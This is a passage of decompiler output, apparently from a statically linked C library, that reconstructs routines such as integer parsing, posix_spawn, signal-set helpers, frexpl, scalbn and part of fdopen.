      uVar4 = (uint)*pbVar2;
    }
  } while ((uVar4 - 9 < 5) || (uVar4 == 0x20));
  iVar16 = 0;
  if ((uVar4 - 0x2b & 0xfffffffd) == 0) {
    pbVar2 = *(byte **)(param_1 + 8);
    iVar16 = -(uint)(uVar4 == 0x2d);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
  }
  if ((param_2 & 0xffffffef) == 0) {
    if (uVar4 != 0x30) {
      bVar10 = table[(long)(int)uVar4 + 1];
      if (param_2 == 0) {
        if (bVar10 < 10) goto LAB_0010e8d1;
      }
      else if (bVar10 < 0x10) goto LAB_0010ea0a;
LAB_0010e940:
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      __shlim(param_1,0);
LAB_0010e959:
      piVar9 = __errno_location();
      *piVar9 = 0x16;
      return 0;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
    if ((uVar4 | 0x20) != 0x78) {
      uVar7 = (ulong)(byte)table[(long)(int)uVar4 + 1];
      if (param_2 == 0) {
        bVar10 = 3;
        param_2 = 8;
      }
      else {
        bVar10 = 4;
        param_2 = 0x10;
      }
      if ((byte)table[(long)(int)uVar4 + 1] < param_2) goto LAB_0010ea15;
LAB_0010eb35:
      uVar12 = 0;
      goto LAB_0010eb40;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
    bVar10 = table[(long)(int)uVar4 + 1];
    if (0xf < bVar10) {
      if (*(long *)(param_1 + 0xc0) < 0) {
        if (param_3 != 0) {
          return 0;
        }
      }
      else {
        if (param_3 != 0) {
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -2;
          return 0;
        }
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      __shlim(param_1,0);
      return 0;
    }
LAB_0010ea0a:
    uVar7 = (ulong)bVar10;
    bVar10 = 4;
    param_2 = 0x10;
LAB_0010ea15:
    uVar12 = 0;
    do {
      pbVar2 = *(byte **)(param_1 + 8);
      uVar4 = (int)uVar12 << (bVar10 & 0x1f) | (uint)uVar7;
      uVar12 = (ulong)uVar4;
      if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
        uVar13 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar13 = (uint)*pbVar2;
      }
      lVar6 = (long)(int)uVar13;
      bVar1 = table[lVar6 + 1];
      uVar7 = (ulong)bVar1;
    } while ((bVar1 < param_2) && (uVar4 < 0x8000000));
    if (bVar1 < param_2) {
      do {
        if (0xffffffffffffffffU >> (bVar10 & 0x3f) < uVar12) {
          uVar4 = (uint)(byte)table[lVar6 + 1];
          goto LAB_0010ec53;
        }
        pbVar2 = *(byte **)(param_1 + 8);
        uVar12 = uVar12 << (bVar10 & 0x3f) | uVar7;
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          uVar4 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar4 = (uint)*pbVar2;
        }
        lVar6 = (long)(int)uVar4;
        uVar7 = (ulong)(byte)table[lVar6 + 1];
      } while ((byte)table[lVar6 + 1] < param_2);
    }
  }
  else {
    uVar7 = (ulong)(byte)table[(long)(int)uVar4 + 1];
    if (param_2 <= (byte)table[(long)(int)uVar4 + 1]) goto LAB_0010e940;
    if (param_2 == 10) {
LAB_0010e8d1:
      if (9 < uVar4 - 0x30) goto LAB_0010eb35;
      uVar12 = 0;
      do {
        uVar13 = (uVar4 - 0x30) + (int)uVar12 * 10;
        uVar12 = (ulong)uVar13;
        pbVar2 = *(byte **)(param_1 + 8);
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          uVar4 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar4 = (uint)*pbVar2;
        }
        uVar14 = uVar4 - 0x30;
      } while ((uVar14 < 10) && (uVar13 < 0x19999999));
      uVar7 = uVar12;
      if (uVar14 < 10) {
        do {
          uVar12 = (long)(int)uVar14 + uVar7 * 10;
          if (CARRY8((long)(int)uVar14,uVar7 * 10)) goto LAB_0010ed27;
          pbVar2 = *(byte **)(param_1 + 8);
          if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
            uVar4 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 8) = pbVar2 + 1;
            uVar4 = (uint)*pbVar2;
          }
          uVar14 = uVar4 - 0x30;
          if (9 < uVar14) goto LAB_0010eb40;
          uVar7 = uVar12;
        } while (uVar12 < 0x199999999999999a);
        if (uVar14 < 10) {
LAB_0010ed27:
          param_2 = 10;
          uVar4 = (uint)(byte)table[(long)(int)uVar4 + 1];
          uVar12 = uVar7;
LAB_0010ec53:
          if (uVar4 < param_2) {
            do {
              while (pbVar2 = *(byte **)(param_1 + 8), pbVar2 != *(byte **)(param_1 + 0xb8)) {
                *(byte **)(param_1 + 8) = pbVar2 + 1;
                if (param_2 <= (byte)table[(long)(int)(uint)*pbVar2 + 1]) goto LAB_0010ecc0;
              }
              iVar5 = __shgetc(param_1);
            } while ((byte)table[(long)iVar5 + 1] < param_2);
LAB_0010ecc0:
            piVar9 = __errno_location();
            *piVar9 = 0x22;
            if ((param_4 & 1) == 0) {
              if (-1 < *(long *)(param_1 + 0xc0)) {
                *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
              }
              if (iVar16 != 0) {
                return -param_4;
              }
              goto LAB_0010ed98;
            }
            if (*(long *)(param_1 + 0xc0) < 0) {
              return param_4;
            }
            *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
            iVar16 = 0;
            uVar12 = param_4;
            goto LAB_0010ecec;
          }
        }
      }
    }
    else {
      uVar12 = 0;
      if ((param_2 - 1 & param_2) == 0) {
        bVar10 = (&DAT_001161c8)[param_2 * 0x17 >> 5 & 7];
        goto LAB_0010ea15;
      }
      do {
        pbVar2 = *(byte **)(param_1 + 8);
        uVar4 = (int)uVar12 * param_2 + (int)uVar7;
        uVar12 = (ulong)uVar4;
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          iVar5 = __shgetc(param_1);
          uVar15 = (ulong)iVar5;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar15 = (ulong)*pbVar2;
        }
        uVar7 = (ulong)(byte)table[uVar15 + 1];
        uVar13 = (uint)(byte)table[uVar15 + 1];
      } while ((uVar13 < param_2) && (uVar4 < 0x71c71c7));
      while (uVar13 < param_2) {
        auVar3._8_8_ = 0;
        auVar3._0_8_ = uVar12;
        uVar8 = SUB168(ZEXT416(param_2) * auVar3,0);
        if ((SUB168(ZEXT416(param_2) * auVar3,8) != 0) ||
           (uVar11 = uVar7 + uVar8, CARRY8(uVar7,uVar8))) {
          uVar4 = (uint)(byte)table[uVar15 + 1];
          goto LAB_0010ec53;
        }
        pbVar2 = *(byte **)(param_1 + 8);
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          iVar5 = __shgetc(param_1);
          uVar15 = (ulong)iVar5;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar15 = (ulong)*pbVar2;
        }
        uVar7 = (ulong)(byte)table[uVar15 + 1];
        uVar12 = uVar11;
        uVar13 = (uint)(byte)table[uVar15 + 1];
      }
    }
  }
LAB_0010eb40:
  if (-1 < *(long *)(param_1 + 0xc0)) {
    *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
  }
  if (uVar12 < param_4) {
    return (uVar12 ^ (long)iVar16) - (long)iVar16;
  }
  if ((param_4 & 1) == 0) {
    if (iVar16 == 0) {
      piVar9 = __errno_location();
LAB_0010ed98:
      *piVar9 = 0x22;
      return param_4 - 1;
    }
    iVar16 = -1;
  }
  if (param_4 < uVar12) {
    piVar9 = __errno_location();
    *piVar9 = 0x22;
    return param_4;
  }
LAB_0010ecec:
  return (uVar12 ^ (long)iVar16) - (long)iVar16;
}


// ---------------------------------------------------------
// Function: __shlim @ 0010ee70
// ---------------------------------------------------------

void __shlim(long param_1,long param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = *(long *)(param_1 + 8);
  *(long *)(param_1 + 0xc0) = param_2;
  *(long *)(param_1 + 200) = *(long *)(param_1 + 0x58) - lVar1;
  lVar2 = *(long *)(param_1 + 0x10);
  if ((param_2 != 0) && (param_2 < lVar2 - lVar1)) {
    lVar2 = lVar1 + param_2;
  }
  *(long *)(param_1 + 0xb8) = lVar2;
  return;
}


// ---------------------------------------------------------
// Function: __shgetc @ 0010eeb0
// ---------------------------------------------------------

int __shgetc(_IO_FILE *param_1)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  char *pcVar4;
  long lVar5;
  char *pcVar6;
  
  pcVar3 = param_1->_IO_read_ptr;
  pcVar2 = param_1->_IO_save_end;
  lVar5._0_4_ = param_1->_mode;
  lVar5._4_1_ = param_1->_unused2[0];
  lVar5._5_1_ = param_1->_unused2[1];
  lVar5._6_1_ = param_1->_unused2[2];
  lVar5._7_1_ = param_1->_unused2[3];
  pcVar4 = pcVar3 + (*(long *)(param_1->_unused2 + 4) - (long)pcVar2);
  if ((lVar5 == 0) || ((long)pcVar4 < lVar5)) {
    iVar1 = __uflow(param_1);
    pcVar3 = param_1->_IO_read_ptr;
    pcVar2 = param_1->_IO_save_end;
    if (-1 < iVar1) {
      pcVar6 = param_1->_IO_read_end;
      if ((*(long *)&param_1->_mode != 0) &&
         (lVar5 = *(long *)&param_1->_mode - (long)(pcVar4 + 1), lVar5 < (long)pcVar6 - (long)pcVar3
         )) {
        pcVar6 = pcVar3 + lVar5;
      }
      param_1->__pad5 = (size_t)pcVar6;
      *(char **)(param_1->_unused2 + 4) = pcVar2 + ((long)(pcVar4 + 1) - (long)pcVar3);
      if (pcVar2 < pcVar3) {
        return iVar1;
      }
      pcVar3[-1] = (char)iVar1;
      return iVar1;
    }
  }
  param_1->__pad5 = (size_t)pcVar3;
  param_1->_mode = -1;
  param_1->_unused2[0] = -1;
  param_1->_unused2[1] = -1;
  param_1->_unused2[2] = -1;
  param_1->_unused2[3] = -1;
  *(char **)(param_1->_unused2 + 4) = pcVar2 + ((long)pcVar4 - (long)pcVar3);
  return -1;
}


// ---------------------------------------------------------
// Function: dummy @ 0010ef70
// ---------------------------------------------------------

undefined8 dummy(undefined8 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: __lctrans @ 0010ef80
// ---------------------------------------------------------

undefined8 __lctrans(undefined8 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: __lctrans_cur @ 0010ef90
// ---------------------------------------------------------

void __lctrans_cur(undefined8 param_1)

{
  long *in_FS_OFFSET;
  
  dummy(param_1,*(undefined8 *)(*(long *)(*in_FS_OFFSET + 0xa8) + 0x28));
  return;
}


// ---------------------------------------------------------
// Function: __fpclassifyl @ 0010efb0
// ---------------------------------------------------------

uint __fpclassifyl(void)

{
  uint uVar1;
  ulong in_stack_00000008;
  ushort in_stack_00000010;
  
  if ((in_stack_00000010 & 0x7fff) == 0 && -1 < (long)in_stack_00000008) {
    return 3 - (in_stack_00000008 == 0);
  }
  uVar1 = (int)((long)in_stack_00000008 >> 0x3f) * -4;
  if (((in_stack_00000010 & 0x7fff) == 0x7fff) && (uVar1 = 0, (long)in_stack_00000008 < 0)) {
    return (uint)((in_stack_00000008 & 0x7fffffffffffffff) == 0);
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: __signbitl @ 0010f000
// ---------------------------------------------------------

ushort __signbitl(void)

{
  ushort in_stack_00000010;
  
  return in_stack_00000010 >> 0xf;
}


// ---------------------------------------------------------
// Function: frexpl @ 0010f010
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined1  [16] frexpl(int *param_1)

{
  longdouble lVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined8 in_stack_00000008;
  ushort uStack0000000000000010;
  undefined6 uStack_2e;
  
  auVar4._8_8_ = _uStack0000000000000010 & 0xffff7fff;
  if ((_uStack0000000000000010 & 0x7fff) == 0) {
    if ((longdouble)CONCAT28(uStack0000000000000010,in_stack_00000008) != (longdouble)0) {
      lVar1 = (longdouble)_DAT_0011548c;
      frexpl();
      *param_1 = *param_1 + -0x78;
      auVar2._10_6_ = uStack_2e;
      auVar2._0_10_ = (longdouble)CONCAT28(uStack0000000000000010,in_stack_00000008) * lVar1;
      return auVar2;
    }
    *param_1 = 0;
  }
  else if ((uStack0000000000000010 & 0x7fff) != 0x7fff) {
    auVar3._8_4_ = ((uint)_uStack0000000000000010 & 0x7fff) - 0x3ffe;
    auVar3._0_8_ = _uStack0000000000000010 & 0xffffffffffff8000 | 0x3ffe;
    *param_1 = auVar3._8_4_;
    auVar3._12_4_ = 0;
    return auVar3;
  }
  auVar4._0_8_ = _uStack0000000000000010;
  return auVar4;
}


// ---------------------------------------------------------
// Function: scalbn @ 0010f0b0
// ---------------------------------------------------------

double scalbn(double __x,int __n)

{
  int iVar1;
  ulong uVar2;
  double dVar3;
  
  uVar2 = (ulong)(uint)__n;
  if (0x3ff < __n) {
    dVar3 = __x * DAT_001154c0;
    if (0x7fe < __n) {
      dVar3 = dVar3 * DAT_001154c0;
      iVar1 = __n + -0x7fe;
      if (0x3ff < iVar1) {
        iVar1 = 0x3ff;
      }
      uVar2 = (ulong)(iVar1 + 0x3ff);
    }
    return dVar3 * (double)(uVar2 << 0x34);
  }
  if (__n < -0x3fe) {
    if (-0x7c8 < __n) {
      return __x * DAT_001154c8 * (double)((ulong)(__n + 0x7c8) << 0x34);
    }
    __x = __x * DAT_001154c8 * DAT_001154c8;
    __n = __n + 0x792;
    if (__n < -0x3fe) {
      __n = -0x3fe;
    }
  }
  return __x * (double)((ulong)(__n + 0x3ff) << 0x34);
}


// ---------------------------------------------------------
// Function: wctomb @ 0010f160
// ---------------------------------------------------------

int wctomb(char *__s,wchar_t __wchar)

{
  size_t sVar1;
  
  if (__s != (char *)0x0) {
    sVar1 = wcrtomb(__s,__wchar,(mbstate_t *)0x0);
    return (int)sVar1;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: child @ 0010f180
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010f552) */
/* WARNING: Removing unreachable block (ram,0x0010f2d0) */
/* WARNING: Removing unreachable block (ram,0x0010f541) */
/* WARNING: Removing unreachable block (ram,0x0010f2a6) */
/* WARNING: Removing unreachable block (ram,0x0010f2e9) */
/* WARNING: Removing unreachable block (ram,0x0010f4d0) */

void child(int *param_1)

{
  uint *puVar1;
  int iVar2;
  uint uVar3;
  int *piVar4;
  code *pcVar5;
  long lVar6;
  __sigset_t *__newmask;
  long *plVar7;
  long *plVar8;
  int __signo;
  long in_FS_OFFSET;
  int local_15c;
  sigset_t local_158;
  long local_d8 [19];
  undefined8 local_40;
  
  __signo = 1;
  local_15c = param_1[1];
  puVar1 = *(uint **)(param_1 + 0x26);
  local_40 = *(undefined8 *)(in_FS_OFFSET + 0x28);
  plVar7 = local_d8;
  for (lVar6 = 0x13; lVar6 != 0; lVar6 = lVar6 + -1) {
    *plVar7 = 0;
    plVar7 = plVar7 + 1;
  }
  lVar6 = *(long *)(param_1 + 0x24);
  close(*param_1);
  __get_handler_set(&local_158);
LAB_0010f223:
  do {
    if (((*puVar1 & 4) == 0) || (iVar2 = sigismember((sigset_t *)(puVar1 + 2),__signo), iVar2 == 0))
    {
      iVar2 = sigismember(&local_158,__signo);
      if (iVar2 != 0) {
        if (__signo - 0x20U < 3) {
          local_d8[0] = 1;
          __libc_sigaction(__signo,local_d8,0);
          __signo = __signo + 1;
        }
        else {
          __libc_sigaction(__signo,0,local_d8);
          if (local_d8[0] != 1) goto LAB_0010f200;
          __signo = __signo + 1;
          if (__signo == 0x41) break;
        }
        goto LAB_0010f223;
      }
    }
    else {
LAB_0010f200:
      local_d8[0] = 0;
      __libc_sigaction(__signo,local_d8,0);
    }
    __signo = __signo + 1;
  } while (__signo != 0x41);
  uVar3 = *puVar1;
  if ((uVar3 & 0x80) != 0) {
    syscall();
    uVar3 = *puVar1;
  }
  if ((uVar3 & 2) == 0) {
    if ((uVar3 & 1) == 0) {
      if ((lVar6 != 0) && (plVar7 = *(long **)(lVar6 + 8), plVar7 != (long *)0x0)) {
        do {
          plVar8 = plVar7;
          plVar7 = (long *)*plVar8;
        } while ((long *)*plVar8 != (long *)0x0);
        do {
          if (*(int *)((long)plVar8 + 0x14) == local_15c) {
            syscall();
            local_15c = 0x20;
            syscall();
          }
          switch((int)plVar8[2]) {
          case 1:
            syscall();
            break;
          case 2:
            if (local_15c == (int)plVar8[3]) goto LAB_0010f4bc;
            if (*(int *)((long)plVar8 + 0x14) == (int)plVar8[3]) {
              syscall();
              syscall();
            }
            else {
              syscall();
            }
            break;
          case 3:
            syscall();
            if (*(int *)((long)plVar8 + 0x14) != 2) {
              syscall();
              syscall();
            }
            break;
          case 4:
            goto LAB_0010f369;
          case 5:
LAB_0010f369:
            syscall();
          }
          plVar8 = (long *)plVar8[1];
        } while (plVar8 != (long *)0x0);
      }
      syscall();
      __newmask = (__sigset_t *)(param_1 + 2);
      if ((*puVar1 & 8) != 0) {
        __newmask = (__sigset_t *)(puVar1 + 0x22);
      }
      pthread_sigmask(2,__newmask,(__sigset_t *)0x0);
      pcVar5 = *(code **)(puVar1 + 0x44);
      if (pcVar5 == (code *)0x0) {
        pcVar5 = execve;
      }
      (*pcVar5)(*(undefined8 *)(param_1 + 0x22),*(undefined8 *)(param_1 + 0x28),
                *(undefined8 *)(param_1 + 0x2a));
      piVar4 = __errno_location();
      if (*piVar4 == 0) goto LAB_0010f3f9;
    }
    else {
      syscall();
      syscall();
    }
  }
  else {
    syscall();
  }
LAB_0010f4bc:
  syscall();
LAB_0010f3f9:
                    /* WARNING: Subroutine does not return */
  _exit(0x7f);
}


// ---------------------------------------------------------
// Function: posix_spawn @ 0010f590
// ---------------------------------------------------------

int posix_spawn(pid_t *__pid,char *__path,posix_spawn_file_actions_t *__file_actions,
               posix_spawnattr_t *__attrp,char **__argv,char **__envp)

{
  int iVar1;
  ssize_t sVar2;
  int *piVar3;
  long lVar4;
  posix_spawnattr_t *ppVar5;
  long in_FS_OFFSET;
  byte bVar6;
  int local_1664;
  int local_1660 [2];
  undefined1 local_1658 [152];
  char *local_15c0;
  posix_spawn_file_actions_t *local_15b8;
  posix_spawnattr_t *local_15b0;
  char **local_15a8;
  char **local_15a0;
  posix_spawnattr_t local_1598 [16];
  undefined1 local_48 [8];
  long local_40;
  
  bVar6 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_1664 = 0;
  pthread_setcancelstate(1,local_1660);
  if (__attrp == (posix_spawnattr_t *)0x0) {
    ppVar5 = local_1598;
    for (lVar4 = 0x2a; lVar4 != 0; lVar4 = lVar4 + -1) {
      ppVar5->__flags = 0;
      *(undefined2 *)&ppVar5->field_0x2 = 0;
      ppVar5->__pgrp = 0;
      ppVar5 = (posix_spawnattr_t *)((long)ppVar5 + ((ulong)bVar6 * -2 + 1) * 8);
    }
    __attrp = local_1598;
  }
  local_1658._0_4_ = 0xffffffff;
  local_1658._4_4_ = 0xffffffff;
  local_1658._8_4_ = 0xffffffff;
  local_1658._12_4_ = 0xffffffff;
  local_15c0 = __path;
  local_15b8 = __file_actions;
  local_15b0 = __attrp;
  local_15a8 = __argv;
  local_15a0 = __envp;
  pthread_sigmask(0,(__sigset_t *)local_1658,(__sigset_t *)(local_1658 + 0x18));
  __lock(&__abort_lock);
  iVar1 = pipe2((int *)(local_1658 + 0x10),0x80000);
  if (iVar1 == 0) {
    iVar1 = __clone(child,local_48,0x4111,local_1658 + 0x10);
    close(local_1658._20_4_);
    __unlock(&__abort_lock);
    if (iVar1 < 1) {
      local_1664 = -iVar1;
    }
    else {
      sVar2 = read(local_1658._16_4_,&local_1664,4);
      if (sVar2 == 4) {
        local_1660[1] = 0;
        waitpid(iVar1,local_1660 + 1,0);
      }
      else {
        local_1664 = 0;
      }
    }
    close(local_1658._16_4_);
    if ((local_1664 == 0) && (__pid != (pid_t *)0x0)) {
      *__pid = iVar1;
    }
  }
  else {
    __unlock(&__abort_lock);
    piVar3 = __errno_location();
    local_1664 = *piVar3;
  }
  pthread_sigmask(2,(__sigset_t *)(local_1658 + 0x18),(__sigset_t *)0x0);
  pthread_setcancelstate(local_1660[0],(int *)0x0);
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return local_1664;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: posix_spawn_file_actions_addclose @ 0010f780
// ---------------------------------------------------------

int posix_spawn_file_actions_addclose(posix_spawn_file_actions_t *__file_actions,int __fd)

{
  __spawn_action *p_Var1;
  int iVar2;
  __spawn_action *p_Var3;
  
  if (-1 < __fd) {
    p_Var3 = (__spawn_action *)__libc_malloc(0x28);
    if (p_Var3 == (__spawn_action *)0x0) {
      iVar2 = 0xc;
    }
    else {
      *(long *)(p_Var3 + 0x10) = CONCAT44(__fd,1);
      p_Var1 = __file_actions->__actions;
      *(__spawn_action **)p_Var3 = p_Var1;
      if (p_Var1 != (__spawn_action *)0x0) {
        *(__spawn_action **)(p_Var1 + 8) = p_Var3;
      }
      *(long *)(p_Var3 + 8) = 0;
      __file_actions->__actions = p_Var3;
      iVar2 = 0;
    }
    return iVar2;
  }
  return 9;
}


// ---------------------------------------------------------
// Function: posix_spawn_file_actions_adddup2 @ 0010f800
// ---------------------------------------------------------

int posix_spawn_file_actions_adddup2
              (posix_spawn_file_actions_t *__file_actions,int __fd,int __newfd)

{
  __spawn_action *p_Var1;
  int iVar2;
  __spawn_action *p_Var3;
  
  if (-1 < (__fd | __newfd)) {
    p_Var3 = (__spawn_action *)__libc_malloc(0x28);
    if (p_Var3 == (__spawn_action *)0x0) {
      iVar2 = 0xc;
    }
    else {
      *(int *)(p_Var3 + 0x18) = __fd;
      *(long *)(p_Var3 + 0x10) = CONCAT44(__newfd,2);
      p_Var1 = __file_actions->__actions;
      *(__spawn_action **)p_Var3 = p_Var1;
      if (p_Var1 != (__spawn_action *)0x0) {
        *(__spawn_action **)(p_Var1 + 8) = p_Var3;
      }
      *(long *)(p_Var3 + 8) = 0;
      __file_actions->__actions = p_Var3;
      iVar2 = 0;
    }
    return iVar2;
  }
  return 9;
}


// ---------------------------------------------------------
// Function: posix_spawn_file_actions_destroy @ 0010f880
// ---------------------------------------------------------

int posix_spawn_file_actions_destroy(posix_spawn_file_actions_t *__file_actions)

{
  __spawn_action *p_Var1;
  __spawn_action *p_Var2;
  
  p_Var2 = __file_actions->__actions;
  while (p_Var2 != (__spawn_action *)0x0) {
    p_Var1 = *(__spawn_action **)p_Var2;
    __libc_free(p_Var2);
    p_Var2 = p_Var1;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: posix_spawn_file_actions_init @ 0010f8b0
// ---------------------------------------------------------

int posix_spawn_file_actions_init(posix_spawn_file_actions_t *__file_actions)

{
  __file_actions->__actions = (__spawn_action *)0x0;
  return 0;
}


// ---------------------------------------------------------
// Function: posix_spawnattr_destroy @ 0010f8c0
// ---------------------------------------------------------

int posix_spawnattr_destroy(posix_spawnattr_t *__attr)

{
  return 0;
}


// ---------------------------------------------------------
// Function: posix_spawnattr_init @ 0010f8d0
// ---------------------------------------------------------

int posix_spawnattr_init(posix_spawnattr_t *__attr)

{
  long lVar1;
  
  for (lVar1 = 0x2a; lVar1 != 0; lVar1 = lVar1 + -1) {
    __attr->__flags = 0;
    *(undefined2 *)&__attr->field_0x2 = 0;
    __attr->__pgrp = 0;
    __attr = (posix_spawnattr_t *)&__attr->__sd;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: posix_spawnattr_setflags @ 0010f8e0
// ---------------------------------------------------------

int posix_spawnattr_setflags(posix_spawnattr_t *_attr,short __flags)

{
  int iVar1;
  
  iVar1 = 0x16;
  if ((uint)(int)__flags < 0x100) {
    *(int *)_attr = (int)__flags;
    iVar1 = 0;
  }
  return iVar1;
}


// ---------------------------------------------------------
// Function: posix_spawnattr_setsigdefault @ 0010f900
// ---------------------------------------------------------

int posix_spawnattr_setsigdefault(posix_spawnattr_t *__attr,sigset_t *__sigdefault)

{
  ulong uVar1;
  
  uVar1 = __sigdefault->__val[1];
  (__attr->__sd).__val[0] = __sigdefault->__val[0];
  (__attr->__sd).__val[1] = uVar1;
  uVar1 = __sigdefault->__val[3];
  (__attr->__sd).__val[2] = __sigdefault->__val[2];
  (__attr->__sd).__val[3] = uVar1;
  uVar1 = __sigdefault->__val[5];
  (__attr->__sd).__val[4] = __sigdefault->__val[4];
  (__attr->__sd).__val[5] = uVar1;
  uVar1 = __sigdefault->__val[7];
  (__attr->__sd).__val[6] = __sigdefault->__val[6];
  (__attr->__sd).__val[7] = uVar1;
  uVar1 = __sigdefault->__val[9];
  (__attr->__sd).__val[8] = __sigdefault->__val[8];
  (__attr->__sd).__val[9] = uVar1;
  uVar1 = __sigdefault->__val[0xb];
  (__attr->__sd).__val[10] = __sigdefault->__val[10];
  (__attr->__sd).__val[0xb] = uVar1;
  uVar1 = __sigdefault->__val[0xd];
  (__attr->__sd).__val[0xc] = __sigdefault->__val[0xc];
  (__attr->__sd).__val[0xd] = uVar1;
  uVar1 = __sigdefault->__val[0xf];
  (__attr->__sd).__val[0xe] = __sigdefault->__val[0xe];
  (__attr->__sd).__val[0xf] = uVar1;
  return 0;
}


// ---------------------------------------------------------
// Function: posix_spawnattr_setsigmask @ 0010f950
// ---------------------------------------------------------

int posix_spawnattr_setsigmask(posix_spawnattr_t *__attr,sigset_t *__sigmask)

{
  ulong uVar1;
  
  uVar1 = __sigmask->__val[1];
  (__attr->__ss).__val[0] = __sigmask->__val[0];
  (__attr->__ss).__val[1] = uVar1;
  uVar1 = __sigmask->__val[3];
  (__attr->__ss).__val[2] = __sigmask->__val[2];
  (__attr->__ss).__val[3] = uVar1;
  uVar1 = __sigmask->__val[5];
  (__attr->__ss).__val[4] = __sigmask->__val[4];
  (__attr->__ss).__val[5] = uVar1;
  uVar1 = __sigmask->__val[7];
  (__attr->__ss).__val[6] = __sigmask->__val[6];
  (__attr->__ss).__val[7] = uVar1;
  uVar1 = __sigmask->__val[9];
  (__attr->__ss).__val[8] = __sigmask->__val[8];
  (__attr->__ss).__val[9] = uVar1;
  uVar1 = __sigmask->__val[0xb];
  (__attr->__ss).__val[10] = __sigmask->__val[10];
  (__attr->__ss).__val[0xb] = uVar1;
  uVar1 = __sigmask->__val[0xd];
  (__attr->__ss).__val[0xc] = __sigmask->__val[0xc];
  (__attr->__ss).__val[0xd] = uVar1;
  uVar1 = __sigmask->__val[0xf];
  (__attr->__ss).__val[0xe] = __sigmask->__val[0xe];
  (__attr->__ss).__val[0xf] = uVar1;
  return 0;
}


// ---------------------------------------------------------
// Function: __block_all_sigs @ 0010f9c0
// ---------------------------------------------------------

undefined1  [16] __block_all_sigs(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}


// ---------------------------------------------------------
// Function: __block_app_sigs @ 0010f9e0
// ---------------------------------------------------------

undefined1  [16] __block_app_sigs(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}


// ---------------------------------------------------------
// Function: __restore_sigs @ 0010fa00
// ---------------------------------------------------------

undefined1  [16] __restore_sigs(void)

{
  syscall();
  return ZEXT816(0xe);
}


// ---------------------------------------------------------
// Function: sigismember @ 0010fa20
// ---------------------------------------------------------

int sigismember(sigset_t *__set,int __signo)

{
  uint uVar1;
  
  uVar1 = 0;
  if (__signo - 1U < 0x40) {
    uVar1 = (uint)(__set->__val[0] >> ((byte)(__signo - 1U) & 0x3f)) & 1;
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: fdopen @ 0010fa40
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010fbe0) */

FILE * fdopen(int __fd,char *__modes)

{
  long lVar1;
  undefined *puVar2;
  uint uVar3;
  char *pcVar4;
  uint *__s;
  FILE *pFVar5;
  int *piVar6;
  long in_FS_OFFSET;
  bool bVar7;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  pcVar4 = strchr("rwa",(int)*__modes);
  if (pcVar4 == (char *)0x0) {
    piVar6 = __errno_location();
    *piVar6 = 0x16;
  }
  else {
    __s = (uint *)malloc(0x4f0);
    if (__s != (uint *)0x0) {
      memset(__s,0,0xe8);
      pcVar4 = strchr(__modes,0x2b);
      if (pcVar4 == (char *)0x0) {
        *__s = (uint)(*__modes == 'r') * 4 + 4;
      }
      pcVar4 = strchr(__modes,0x65);
      if (pcVar4 != (char *)0x0) {
        syscall();
      }
      if (*__modes == 'a') {
        syscall();
        syscall();
        uVar3 = *__s | 0x80;
        *__s = uVar3;
      }
      else {
        uVar3 = *__s;
      }
      __s[0x1e] = __fd;
      *(uint **)(__s + 0x16) = __s + 0x3c;
      __s[0x18] = 0x400;
      __s[0x19] = 0;
